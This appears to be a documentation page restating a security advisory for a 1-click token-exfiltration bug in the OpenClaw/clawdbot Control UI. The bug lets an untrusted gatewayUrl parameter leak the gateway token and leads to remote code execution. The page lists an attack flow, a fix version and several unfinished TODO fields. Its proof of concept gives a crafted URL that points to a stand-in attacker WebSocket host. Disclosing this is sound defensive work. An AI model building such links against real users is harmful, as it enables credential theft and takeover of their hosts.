---
title: "GHSA-g8p2-7wf7-98mq: 1-Click RCE via Authentication Token Exfiltration"
sidebar_label: "GHSA-g8p2-7wf7-98mq"
---

import SeverityBadge from '@site/src/components/SeverityBadge';

# 1-Click RCE via Authentication Token Exfiltration From gatewayUrl

<SeverityBadge severity="High" />

## Overview

The Control UI trusts the `gatewayUrl` parameter from the query string without validation, auto-connecting on page load and sending the stored gateway authentication token to the specified WebSocket endpoint. An attacker can craft a link that exfiltrates the victim's gateway token to an attacker-controlled server.

## Severity & Identifiers

| Field | Value |
|-------|-------|
| **GHSA ID** | GHSA-g8p2-7wf7-98mq |
| **CVE** | TODO — check NVD |
| **Severity** | High |
| **CVSS Score** | TODO |
| **Published** | Jan 31, 2026 |
| **Published By** | steipete |

## Affected Versions

- **Affected:** clawdbot (npm) &lt;= v2026.1.28
- **Fixed In:** v2026.1.29

## Technical Details

When a user opens the OpenClaw Control UI, the application reads the `gatewayUrl` parameter from the URL query string. If present, it overrides the default gateway endpoint and initiates a WebSocket connection to the specified URL. During the connection handshake, the UI sends the stored gateway authentication token as part of the WebSocket payload.

**Attack Flow:**

1. Attacker crafts a URL with a malicious `gatewayUrl` pointing to an attacker-controlled WebSocket server
2. Victim clicks the link (1-click interaction)
3. The Control UI auto-connects to the attacker's server, sending the stored gateway token
4. Attacker captures the token and uses it to authenticate to the victim's actual Gateway
5. With gateway access, the attacker can invoke arbitrary commands via the Gateway API → RCE

**Vulnerability Type:** Token Exfiltration / RCE

**Root Cause:** The Control UI trusts user-controlled URL parameters for security-critical connection configuration without any validation, origin checking, or user confirmation.

**Key Insight:** This attack works even on loopback-only deployments because the victim's own browser initiates the outbound WebSocket connection to the attacker's server — bypassing network-level access controls.

## Impact

- **Token Exfiltration:** Attacker obtains a valid gateway authentication token
- **Full Gateway Access:** The stolen token grants full API access to the victim's Gateway
- **Remote Code Execution:** Gateway API access enables arbitrary command execution on the host
- **1-Click Attack:** Requires only that the victim click a crafted link

## Proof of Concept

The attack can be demonstrated by:

1. Setting up a WebSocket server that logs incoming connection payloads
2. Crafting a URL: `https://victim-openclaw-ui/?gatewayUrl=wss://attacker.example.com`
3. Having a victim with a stored gateway token click the link
4. Observing the token in the attacker's WebSocket server logs

**PoC Status:** Attack flow is straightforward to reproduce from advisory description.

## Remediation

The fix adds validation of the `gatewayUrl` parameter to ensure it points to a trusted endpoint. The UI no longer auto-connects to arbitrary WebSocket URLs from query string parameters without user confirmation.

**Fix Version:** v2026.1.29

## References

- [GitHub Security Advisory](https://github.com/openclaw/openclaw/security/advisories/GHSA-g8p2-7wf7-98mq)
- TODO: NVD link if CVE assigned
